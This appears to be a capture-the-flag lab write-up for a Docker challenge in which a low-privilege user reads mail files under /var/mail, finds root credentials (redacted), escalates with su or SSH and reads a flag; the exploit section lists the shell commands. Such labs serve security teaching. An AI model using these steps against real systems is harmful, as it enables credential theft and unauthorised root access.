# Password Reuse via Mail Spool

**Category:** Linux  
**Port:** 22

## Objective

Retrieve the flag located in the system.

## Vulnerability

### Source — Mail spool (`/var/mail`)

The system stores internal communications in a local Maildir structure:

```
/var/mail/challenge/
```

The `challenge` user has read access to this directory.

Emails may contain sensitive operational information, including credentials.

### Misconfiguration — Overexposed user data

Mail files are readable by the `challenge` user:

```bash
ls -la /var/mail/challenge
```

This allows access to internal communications that should not be exposed.

### Weak Practice — Credential disclosure

One of the emails contains credentials for another user:

```
User: root
Password: <redacted>
```

These credentials are valid for SSH authentication.

### Impact — Credential reuse

The `root` account reuses credentials exposed in internal communications.

This allows lateral movement from `challenge` → `root`.

### Flag location

The flag is stored in the home directory of the `root` user:

```
/home/root/flag.txt
```

File permissions restrict access to the owner only.

## Exploit

### Step 1 — Enumerate mail

```bash
ls /var/mail/challenge
cat /var/mail/challenge/cur/*
```

Identify credentials inside emails.

### Step 2 — Switch user

```bash
su root
```

Or reconnect via SSH:

```bash
ssh root@<target>
```

### Step 3 — Read the flag

```bash
cat /home/root/flag.txt
```

## Full Flow

```
Attacker                Target system
    |                        |
    |-- SSH challenge ------>|
    |                        |
    |-- Read /var/mail ----->|
    |   find credentials     |
    |                        |
    |-- SSH root -------->|
    |                        |
    |-- Read flag ---------->|
    |                        |
    |<------ FLAG -----------|
```

## Build & Run

```bash
docker build -t password-reuse .
docker run -p 22:22 password-reuse
```
